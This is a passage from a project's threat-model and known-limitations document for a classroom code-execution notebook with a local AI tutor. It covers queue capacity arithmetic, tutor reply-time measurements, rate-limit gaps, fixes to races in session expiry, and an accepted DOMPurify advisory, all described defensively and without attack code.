| Queue fairness under a real class | ✅ **Measured in Q3** — 30 and then 59 real participants competing for slots, no starvation, cap held at exactly 8 throughout. The adversarial case — one participant flooding while the rest wait (Q1, Q2) — is still covered only deterministically, in `queue-fairness.test.ts`. |
| Rescue buffer against a real network drop | ✅ **Verified on a real wifi drop** across two laptops — typed text survived the drop-and-restore, and a sleeping laptop (lid closed 30 s) reconnected and resynced correctly. A captive portal, a buffering proxy and a long-polling-only path remain untested. See **Known limitations**. |
| Concurrent write ordering under a shared store | Not exercised. Per-session serialisation is in place and correct within one process; the Redis compare-and-set it is designed to become has not been written, so the property it protects has only been reasoned about, not tested under real contention. |
| Aggregate concurrency | ✅ **Measured in Q3**, closing the oldest outstanding item in this document. The cap holds exactly; memory came in far under the arithmetic; and the measurement found a defect the arithmetic could not have — a full class compiling at once loses its tail to `QUEUE_TIMEOUT`. See T2 and **Known limitations**. Still one machine, one program shape, and no network between clients and server, so the numbers are a measurement of this host rather than of the design. |

---

## Execution-pipeline correctness fixes (non-security)

Two Phase 2 bugs are worth recording here even though neither is a threat mitigation — they affect whether the system reports results *accurately*, which the rest of this document assumes as a baseline.

- **Doubled file extensions.** Piston's own gcc and Java run scripts append an extension to whatever filename is sent (`main` → `main.cpp`), rather than replacing one. Sending `main.cpp` produced `main.cpp.cpp` on disk, corrupting compiler diagnostics. Fixed by sending the bare filename and letting Piston add the extension. Python and JavaScript were unaffected (they pass the name straight through).
- **Java compile errors mislabeled as runtime crashes.** Piston has no separate compile script for Java — `javac` runs at launch, so a syntax error arrived as runtime stderr with `compileFailed: false`, and was displayed to the student as a program crash rather than a compile error. Fixed by detecting `javac`'s `error: compilation failed` marker in launch output, gated on a non-zero exit code (a program that prints similar text but exits cleanly demonstrably compiled and is left alone).

## Known limitations

- **The application's concurrency cap and the container's are related only by hand.** *(Phase 3.)* `MAX_CONCURRENT_JOBS` (default 8) is enforced in front of Piston by the execution queue, and must stay at or under the container's own `PISTON_MAX_CONCURRENT_JOBS` (default 64). **Nothing enforces that relationship** — the container's value is not readable from this process, so it is recorded in `.env.example`, under T2, and here. Raising one without checking the other silently restores the pre-queue ceiling. This is the same class as the container-configuration limitation below: a value this application depends on, living somewhere it cannot see.

- **A full class compiling at once loses jobs, and the two constants that cause it were chosen independently.** *(Phase 3, measured in Q3 — the most actionable finding of the queue work.)*

  **There is a capacity formula, and nobody had written it down:**

  ```
  students served  ≈  MAX_CONCURRENT_JOBS × MAX_QUEUE_WAIT_MS ÷ job duration
                   =  8 × 30 s ÷ 5 s
                   =  48
  ```

  **Observed: exactly 48.** At 59 students all compiling, 48 reached a runtime and **11 were dropped with `QUEUE_TIMEOUT`** — not refused at submit, not starved by unfairness, but admitted, queued, and aged out while eight-at-a-time drained ahead of them.

  Neither constant is wrong and each has its argument written down: `MAX_CONCURRENT_JOBS = 8` comes from host memory, `MAX_QUEUE_WAIT_MS = 30 s` from a student's attention span. **The defect is entirely that nobody multiplied them.** The product is a class size, it is smaller than the sixty seats the product explicitly sells, and "everyone runs the example at once" is the single most predictable thing a class does. **This is the T2 pattern in a third guise** — two correctly-reasoned limits whose interaction is a third limit nobody stated.

  Note what the formula does *not* contain: a memory term. Q3 measured 92 MiB against a 3.83 GiB VM. The binding resource is time.

  **Five options, recorded rather than taken, because which one is right is a product judgement:**

  1. **Raise `MAX_CONCURRENT_JOBS`.** Capacity scales linearly. **But the trade must be stated: 92 MiB is what *normal use* costs, while attack 16 drove a single compile to 256.0 MB — the ceiling hit exactly — using template recursion any student can copy from the internet.** Sizing from the measured 92 MiB sizes for the honest case and leaves nothing for the deliberate one; the 256 MB figure is the number a cap must survive. A cap of 8 is ~2 GB of adversarial worst case against a 4 GB VM, which is why it is 8.
  2. **Raise `MAX_QUEUE_WAIT_MS`.** Also linear, and costs nothing in memory — but a student stares at "queued" for a minute or more, and the ceiling exists because a result nobody is still waiting for is not worth delivering.
  3. **Let them wait and show position honestly.** The UI already renders "queued — N ahead of you", so the information is there; this is the do-nothing option with the queue's own transparency doing the work.
  4. **Accept the dropped tail.** The message is already actionable and distinct from an execution failure, so a dropped student is told the class was busy rather than sent to debug working code.
  5. **Refuse at submit when the queue is already deeper than it can drain.** The queue knows `waiting`, `maxConcurrent` and `maxQueueWaitMs`; given a service-time estimate it can compute the formula above at admission and refuse immediately rather than accepting a job it can already predict it will drop 30 seconds later. **This is worth doing regardless of which capacity number changes**, because it is not a capacity decision — it is the same lesson as T9's stale indicator: a student who cannot be served should be told *now*, not left watching a spinner that was never going to resolve. It converts a 30-second silence into an instant, honest refusal.

     The input it needs is a service-time estimate, and that is where the care goes. The conservative source is `limitsFor(language)` — already per-language, already the worst case — but sizing from the worst case would refuse honest students during ordinary bursts, which is T9's *other* lesson. A rolling average of observed durations is adaptive and correct in the common case, at the cost of a limit whose behaviour depends on recent history and is therefore harder to reason about after the fact.

  Cheap languages are unaffected: the same 59-student burst in Python drains in about 5 seconds, so this is a compiled-language ceiling rather than a general one. **What must not happen is leaving it undiscovered**, which was the position before Q3 was run.

- **The AI tutor is not usable at class scale, and Phase 4 does not claim it is.** *(Phase 4 — recorded before the build, as a position rather than a finding.)* The tutor runs on a local model under CPU-only inference, on the same machine as the server, because loopback binding is the whole of T7's defence once there is no API key. That choice makes the model the scarcest resource in the system, and it obeys the same formula as the execution queue:

  ```
  asks served per minute  ≈  tutor slots × 60 s ÷ reply time
                          ≈  1 × 60 s ÷ 17–31 s
                          ≈  2–3.5, for the whole server — not per session, not per student
  ```

  The reply time is measured (build step 0, `gemma3:4b`, CPU only, Piston running, on this host), and how it was measured matters as much as the figure:

  | Conditions | Median reply | Notes |
  |---|---|---|
  | First run: Ollama's default 4 threads, ~900-char student cell | **30.7 s** | ~65% of it reading the prompt, not writing the reply |
  | First run: same, ~3,800-char cell (the originally proposed 4,000-char cap) | **74.4 s** | Longer than the 60 s wait ceiling on its own. This is why the code cap was cut to 1,500 characters |
  | Later: 4 threads, ~900-char cell | 17.2 s | **Same configuration as the 30.7 s row.** The host's state alone moved it by ~1.8× |
  | Confirmed constants: 1,500-char cap, 8 threads, interleaved with 4 threads over three rounds | **17.2 s** (8 threads) · 21 s (4 threads) | Worst case at the 200-token reply cap ≈ 27 s |

  Two things follow. First, **reading the student's code costs more than writing the reply** — so the code cap, not the reply cap, is the constant that sets service time. Second, **one host measured the same configuration at 17 s and at 31 s**, so a single benchmark is not a capacity figure. The 2–3.5 range is the honest statement, and P24 re-measures it on whatever host runs a real class.

  Thread count is not a tuning knob that degrades gracefully. On this CPU (4 performance cores, 10 efficiency cores) 8 threads was fastest, 12 made reply generation about 45% slower than 8, and **14 did not complete a single reply in ten minutes**. A setting that can turn the tutor from slow into silent belongs in code with the other per-request options, not in an environment variable — the same reasoning that moved the sandbox limits out of the container under **Two-layer limit enforcement**.

  **At thirty students asking in the same minute, most asks are refused at submit.** That refusal is the designed behaviour, not a failure of it: admission control turns away an ask the queue can already predict it will not serve inside its wait ceiling, and says so with the queue position, rather than holding a student on a spinner for sixty seconds and then dropping them — the lesson of the compiled-language entry above, applied from the start instead of after a measurement.

  **No constant fixes this.** Raising the wait ceiling admits more asks without serving any more of them per minute. Adding slots on a CPU divides the same cores and memory bandwidth between concurrent replies and multiplies context memory per slot; whether batching buys any aggregate throughput at all is measured at build step 0, and it cannot buy the order of magnitude a class-wide burst asks for. Shorter replies and a smaller context window shave reply time at the margin. What changes the number is hardware — a GPU — or a hosted model, which this project has declined: no paid APIs, and student code does not leave the machine.

  So the claim Phase 4 makes is narrow and deliberate. **The tutor is demonstrably correct** — the withholding check, the budgets, the fan-out scoping, refusal without retry — **and is not demonstrably usable at class scale.** This is the same position the aggregate-concurrency work took under T2: write the ceiling down before it is discovered. Attack P24 (thirty scripted students asking at once) measures it; it is not expected to reach a class-scale bar, and not reaching one is not a Phase 4 failure.

  The position never rested on the exact figure. Before step 0 it was written against an estimate of ~25 s. The measurement landed on both sides of that, and the conclusion did not move: even the fastest measured reply serves three and a half asks a minute against a class of thirty.

- **The execute rate limit is two counters, not one.** *(Phase 3.)* Both transports enforce the same number from the same constant — `queue-limits.test.ts` drives both and one test is named for this limitation rather than for a guarantee — but `express-rate-limit` keeps its own store and `realtime/limits.ts` keeps its own `Map`. A client that deliberately alternates transports gets twenty runs a minute on **each**, forty in total. The action budget has had the same property since Phase 3 (240 + 240). It matters less than it looks for the reason given two entries below — the per-participant tier is fairness, not abuse resistance — and because the control that actually bounds host resource use is `MAX_CONCURRENT_JOBS`, which *is* single-point. Making it one bucket means moving the execute budget out of Express middleware and into the chokepoint both transports already call; deferred because it reaches back into the session layer's limiter surface, not because it is hard.

- **`run:cancel` is unmetered.** *(Phase 3.)* It consumes no rate-limit budget, and Q8 sent sixty in twelve seconds without refusal. Each is a lane lookup that finds nothing, so the cost is negligible and this is recorded as an observation rather than a finding — but it is an unmetered verb on an authenticated socket, and the next verb added deserves the question asked deliberately rather than answered by omission.

- **The socket transport has no per-IP execute limit.** *(Phase 3.)* The HTTP route keeps `executeIpRateLimit`; `run:submit` has per-participant and per-session tiers but no address tier. The handshake has the IP, so this is buildable and simply is not built. The per-IP tier exists as the unauthenticated backstop, and its absence here is partly covered by the fact that a socket is already authenticated — but "partly covered" is the honest description, not "unnecessary".
- **Session state is in-memory.** Sessions, participants, tokens, join codes and every workspace live in one process's memory. Nothing survives a restart — a restart ends every classroom in progress — and this is the single thing preventing more than one server instance, since a student routed to a second instance would be told their session does not exist. `SessionStore` exists to make the Redis swap a one-file change. A scope decision, not a security control.
- **Runtime storage.** Language runtimes live on a Docker named volume rather than a host bind mount. This was a performance fix — compiles were spending ~9.5 s wall for ~0.9 s CPU on cross-filesystem header reads — but it also keeps runtime files off the host filesystem.
- **No accounts, and no per-participant revocation.** Identity is a bearer token minted at create or join, valid for exactly one session; there are no users, no passwords, and nothing that carries between sessions. Appropriate for a classroom tool with short-lived sessions, not appropriate if a session carried persistent or sensitive data. There is also no way to remove one participant — the only revocation is ending the session, which revokes everybody at once (A14).
- **Container configuration is not version-controlled.** The env vars in the `docker run` command exist only in shell history and in this document. **This has now cost something twice.** The first instance: the env vars were silently lost, which is why this entry exists. The second: while Q3 was being set up, the Piston container was found stopped — it had exited eleven days earlier and nobody had noticed, because nothing watches it and the suite skips rather than fails when it is absent. It could only be brought back with `docker start piston`, which recovered its original configuration **by luck** — the container object still existed. Had it been pruned, or had the machine been rebuilt, the env vars would have been unrecoverable and `PISTON_MAX_CONCURRENT_JOBS` would have silently returned to its default of 64. That is the fragile backstop this entry describes, failing in exactly the way it predicts, with no error anywhere to indicate it. This is why the per-request limits in `languages.ts` are the primary enforcement mechanism and the container values are a backstop — but the backstop itself remains re-creatable only by hand. A compose file or a provisioning script would close this properly.
- **Host-layer resource limits are environment-specific.** The `.wslconfig` cap described under T2 applies to Docker Desktop on Windows. A deployment on Linux would instead constrain the Piston container directly. In both cases the constraint lives outside the application and is not enforced or verified by it.
- **A compile-stage memory kill is not reported as a memory limit.** g++ traps the kill itself and exits 1, so Piston never reports the exit code 137 that the runtime classifier keys on. The student sees g++'s own `Killed signal terminated program cc1plus`, which is accurate but does not name the limit the way the runtime case does. The peak-memory figure in the run metadata is the only direct evidence of which limit fired.
- **`MAX_RESULT_BYTES` counts UTF-16 code units, not bytes.** Identical for ASCII; a student printing CJK or emoji is truncated at fewer than 64 KB of actual bytes. The limit still functions; the name overstates its precision. *(Renamed from `MAX_STREAM_BYTES` in Phase 3, when it stopped being per-stream and became a budget shared across all three — see Q11. The overstatement recorded here is why the rename mattered: a name that misdescribes its own scope is the same defect in a different place.)*
- **Unbounded concurrent sessions per address.** Session creation is capped at 10/min/IP, but nothing caps how many live sessions one address may *hold*. Against the 4-hour idle TTL that is roughly **2,400 concurrent sessions from a single address**, each holding a join code, a notebook, and room for sixty participant records. This is resource exhaustion and **not** an enumeration weakness, and the distinction is worth keeping straight: 2,400 occupied codes against a keyspace of 656,100,000,000 does not measurably improve a guesser's odds — the arithmetic under T4 already assumes 100 live sessions, generously. The fix is a concurrent-sessions-per-address cap, not a longer code.
- **Per-participant rate limiting is fairness, not abuse resistance.** It guarantees that no single student can starve the class, and it is what fixed the NAT problem Phase 2 created. It provides almost no protection against a deliberate attacker, because participants are cheap: join sixty times and you have sixty budgets. What actually bounds that is the per-session tier plus the sixty-seat cap, which is why both exist. Calling the per-participant limit a security control would overstate it by roughly a factor of sixty.
- **A burned join budget also refuses legitimate joins from the same address.** The limiter runs before the lookup, so once ten failures land, a correct code from that address is refused for the remainder of the window — verified in A13. The direction is deliberate: an enumerator must not be able to buy their budget back with a lucky hit. But the cost falls on a shared school NAT where several students mistype at once. `skipSuccessfulRequests` keeps a clean classroom at zero, so it takes a burst of genuine failures to trigger; a sharp edge rather than a routine one.
- **Session expiry now drops live sockets, and the reap path is serialised.** ✅ *(Fixed in Phase 3 — this was the largest known gap, and it was deliberately done before the queue.)* Detection and reclamation were split as described below: `getLiveSession` returns null for an expired session and no longer reaps, and reclamation belongs to the sweeper alone, inside the per-session lock, with an `expiresAt` re-check and the publish inside the critical section. `releaseJoinCode(code, sessionId)` became conditional. Nine tests in `expiry-reclamation.test.ts` cover it.

  **It was done first, and as a correctness dependency rather than a tidy-up.** The queue drops a session's jobs on `session/ended`. Before this fix that event was never published on expiry, so the cleanup would have been *silently dead* on the expiry path: an expired classroom's queued jobs would have kept their place, dispatched, consumed concurrency slots that live classrooms were waiting for, and delivered output to sockets belonging to a session reaped hours earlier.

  **Three gaps remain, and they are the reason this entry is not simply deleted.** The sweeper's `setInterval` is still not exercised — nothing asserts `startSessionSweeper` actually fires. Concurrent sweeps (two overlapping calls) are untested; only sequential. And the resurrection-race test asserts the invariant but cannot prove it hits the dangerous interleaving — it would not reliably fail against the old code, so the evidence for that one is structural rather than the test. A real four-hour expiry against a live socket is still stood in for by an injected instant.

  The original analysis follows, kept because the reasoning about *why* the obvious fix was wrong is what generalises.

  Ending a session explicitly publishes `session/ended` and disconnects everyone (S13). **Expiry did not.** `publishSessionEvent` is called from `endSession` but not from `reap`, and `reap` is reached from six places of which only three sit inside the per-session write lock — the other three are `authenticate` (every handshake and every HTTP request), the three socket snapshot readers, and the background sweeper. Three consequences, all live at the time:
  - **A silent client sits on a frozen notebook believing it is in a lesson.** Nothing is *streamed* to it — after the reap no write to that session can commit, so there is nothing to broadcast — and any client that sends something is told `SESSION_GONE` and drops to the gate. But a client that says nothing is never told, and the server holds its socket, room memberships and presence entry for the life of the process.
  - **The sweeper can be clobbered by an in-flight write.** `sweepExpiredSessions` deletes with no lock while `applyAction` may be mid-critical-section holding a copy of the whole session; if the delete lands between that read and its write-back, **the expired session is resurrected** with its join code already released. Same class as the lost update under T3, arrived at from the sweeper side.
  - **`releaseJoinCode` is unguarded.** It deletes the code unconditionally without checking that it still belongs to that session, so a double reap — the lazy check racing the sweeper — could delete a code that has since been re-claimed by a different classroom. The window is tiny on one thread against a keyspace of 656,100,000,000, but it is the "students into a stranger's classroom" failure that `claimJoinCode` is explicitly written to prevent, approached from the release side, which was never guarded.

  Moving the publish into `reap` was *not* the fix, and this is the part worth keeping. It would have placed publication outside the critical section on most paths and broken the commit-order-equals-broadcast-order property that justified putting the event bus in the service — and wrapping `reap` in the lock would have deadlocked, since three of its six callers were already inside it. **The obvious one-line fix was wrong in two independent ways, and neither was visible from the call site.**

  What was done instead: split detection from reclamation. `getLiveSession` returns null for an expired session (expiry-enforced-on-read, the actual guarantee, unchanged) and reclamation is the sweeper's alone, serialised, with an `expiresAt` re-check and the publish inside the lock. That makes `session/ended` idempotent by construction and closes the resurrection race, at the cost of holding an expired session's memory until the next sweep — already the sweeper's documented behaviour. `releaseJoinCode(code, sessionId)` became conditional, which is the Redis-correct shape anyway. Full analysis in `PHASE-3B-II.md`.

- **A student cannot pull a teacher's correction into their fork.** *(Deferred to a later phase.)* Because a teacher edit never writes a student's fork, a student who has never touched cell 3 keeps the old text after the teacher fixes a typo there: the pane shows the new version, their copy shows the old, and there is no way to close the gap. The scoped design is a `fork/pullCell` action written through `applyAction` by the student's own token — no new authorization surface — but it forces a redefinition of `originalCode` from "the teacher's text at fork time" to "at my last sync point", it destroys the ability to revert to the pre-pull text, and per-cell pull cannot express deletions at all: a cell present in the fork and absent from the canonical notebook is indistinguishable between "the teacher deleted it" and "I wrote it". Deferred rather than improvised.

- **The rescue buffer covers text, not structure.** A `cell/edit` that fails to send is kept and offered back; a lost `cell/insert`, `cell/delete` or `cell/move` is not. "Restore this text" is not the right offer for a structural change and no correct offer was invented for one.

- **Real-time sync is single-instance, like everything else.** The event bus is an in-process callback registry, so two server instances would broadcast only to their own connections. This widens the existing in-memory-store limitation from "sessions do not work across instances" to "sessions and sync do not work across instances". The bus is the seam where Redis pub/sub lands, and the call sites do not change shape when it does.

- **Real network conditions: partially tested. Contention and scale: not.** Until this point reconnection had only been exercised by killing a socket programmatically. It has now been run across two laptops on real wifi, with Python, and four things held:
  - A laptop put to sleep (lid closed, 30 s) reconnects and resyncs correctly on wake.
  - A genuine wifi drop-and-restore preserves typed text via the rescue buffer (S10's offline path, for the first time under a real disconnect rather than a simulated one).
  - Concurrent runs submitted from both participants queue without issue.
  - Ending the session drops the student cleanly.

  What that run also found was not a network defect at all — see the **LAN** row under **A green result for the wrong reason**: the app was broken on any non-localhost HTTP origin and no test could have said so.

  Still untested: a captive portal, a buffering proxy, and a long-polling-only path. Per-session write serialisation remains correct within one process and untested under genuine concurrent load; sockets added a second door to the same untested corridor rather than testing it. And nothing has been run with sixty connected participants, so the fan-out cost of a canonical broadcast times sixty per teacher keystroke-flush is arithmetic, not a measurement.

- **The security principal is a participant, not a connection — and the socket transport kept it that way.** One participant can hold several connections: two tabs, a reconnect, a phone alongside a laptop. Any transport must resolve a connection to a participant once at handshake and key every authorization decision on that participant. Binding checks to a socket object would re-derive identity per transport rather than looking it up, which is how an HTTP path and a socket path come to disagree about who somebody is. Recorded explicitly because the Phase 2 text for T3 said "the acting socket", and an inherited sentence is exactly how a wrong unit gets built. **This is now implemented and verified** — see T3 and S1–S15 — and is kept here as the standing constraint for every future transport rather than as an outstanding decision.
- **Validation errors do not name the offending field.** A malformed action returns `Invalid input: expected string, received undefined` with no path, because `z.flattenError` is applied at the top level and issues nested inside `action` collapse onto that one key. Unrecognised keys *are* named, which is the case that matters for smuggled authority; missing and mistyped ones are not. This is a debugging-ergonomics gap rather than a security one — the action schema is public, so naming the field would leak nothing — and it is recorded rather than changed because the fix means returning full issue paths, which is a change to the response contract and not a Phase 3 change.
- **`monaco-editor` ships a vulnerable `dompurify`.** `monaco-editor@0.56` depends on `dompurify <=3.4.12`, which carries four advisories; the most serious is [GHSA-55q2-fjhq-7xh7](https://github.com/advisories/GHSA-55q2-fjhq-7xh7) — moderate, an `IN_PLACE` hook removal leaving a detached subtree executable, i.e. XSS. npm's only offered fix is `monaco-editor@0.53.0`, a semver-major downgrade, so this is accepted rather than patched. DOMPurify sits in Monaco's markdown-rendering path — hover cards and suggest-widget documentation — which today is fed only by the local user's own document and Monaco's own bundled language definitions; program output is rendered by React outside Monaco entirely (T5). The exposure is therefore not currently reachable by one participant against another. **That is a property of how Monaco is used, not a fix, and it was re-checked in Phase 3 as promised.** The property was preserved deliberately rather than by luck: the student's live view of the teacher's notebook renders as React text in a `<pre>`, not as a Monaco editor, so one participant's text still never reaches another participant's Monaco instance — with a browser assertion pinning it (see T5). It must be re-checked again if the teacher is ever given a view of a student's workspace, which the existing owner-gated HTTP route already allows and no UI currently uses. (The other two `npm audit` findings — `nanoid` via `vite`→`postcss`, `brace-expansion` via `eslint`→`minimatch` — are dev-tree only and reach neither the browser bundle nor the server runtime.)

- **Dev-only code is compiled out by a build flag, and that flag is the whole guarantee.** *(Build hygiene — rated deliberately low.)* `window.__opcodeRealtime` exposes the live socket and can open new ones. It grants **no capability a student does not already have**: a student can open an authenticated socket from a console with their own token regardless, and `session-token.ts` already accepts in writing that any script on the page can read that token and "can already do everything the token permits". The handle saves such a script one `sessionStorage.getItem`. What it does leak is minor internals — listener counts, connection status, the socket's manager options.

  The finding worth recording is the *mechanism*, not this payload. The guard was originally `import.meta.env.DEV`, which Vite derives from `NODE_ENV` — so "dev-only code compiles away" was a claim about the build **environment**, not about the source. A build inheriting `NODE_ENV=test` kept it true and shipped the block, which is exactly how `no-dev-globals.test.ts` first failed. It is now `__OPCODE_DEVTOOLS__`, defined from Vite's `command === 'serve'`, which has no environment input, and the bundle test runs the build under `NODE_ENV=test` on purpose so that passing proves the independence. **This generalises past this one block:** the next dev-only affordance might grant something, and nothing in its source would look different.

- **One remote change used to cost two writes.** *(Fixed in Phase 3; recorded because of how it was found.)* Monaco's `onDidChangeModelContent` does not distinguish a keystroke from a programmatic `setValue`, so applying a remote change reported it back up as a local edit. Not a security issue — the echo carried text the server had just sent, through the same authorization as any other edit — but it caused a **lost update between two tabs of one participant**, since the receiving tab wrote the change back as its own. It was invisible for the whole of Phase 3 (where it made every `cell/revert` fire a redundant `cell/edit`) and only became visible once a second participant was watching the push stream. Guarded, regression-tested, and the test verified to fail without the guard.